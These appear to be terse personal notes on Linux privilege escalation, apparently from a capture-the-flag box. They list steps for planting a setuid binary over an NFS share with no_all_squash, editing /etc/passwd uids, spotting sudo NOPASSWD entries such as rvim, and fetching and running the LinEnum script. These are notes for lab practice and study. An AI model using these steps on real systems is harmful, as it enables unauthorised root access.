## Goals
* From nobody to user
* From User to root

## From nobody to normal user 
Methods
* Can attack using user with same uid and gid as with victim uer in victim PC
* Via NFS root_squash,no_all_squash

To use setuid
* Sample code https://github.com/lethanhtung01011980/Notes/blob/master/runAsOtherLinuxUser.c
* su - frank
* vim runAsOtherLinuxUser.c
* gcc runAsOtherLinuxUser.c -o runAsOtherLinuxUser
* chmod u+s runAsOtherLinuxUser
* In victim PC, ./runAsOtherLinuxUser
* **We can edit /etc/passwd to change the uid and gid for a user**

## From user to root
To if can run sudo with "NOPASSWD" aka as **root**: 
* `sudo -l`
* `User frank may run the following commands on this host:`
* `   (frank) NOPASSWD: /opt/logreader/logreader.sh`
* `   (adm) NOPASSWD: /usr/bin/rvim /var/www/html/jailuser/dev/jail.c`

If see "Vim: Warning: Output is not to a terminal"
* Type `ZQ`

Or run LinEnum
* https://github.com/rebootuser/LinEnum
* wget https://github.com/rebootuser/LinEnum/blob/master/LinEnum.sh
* ./LinEnum.sh -t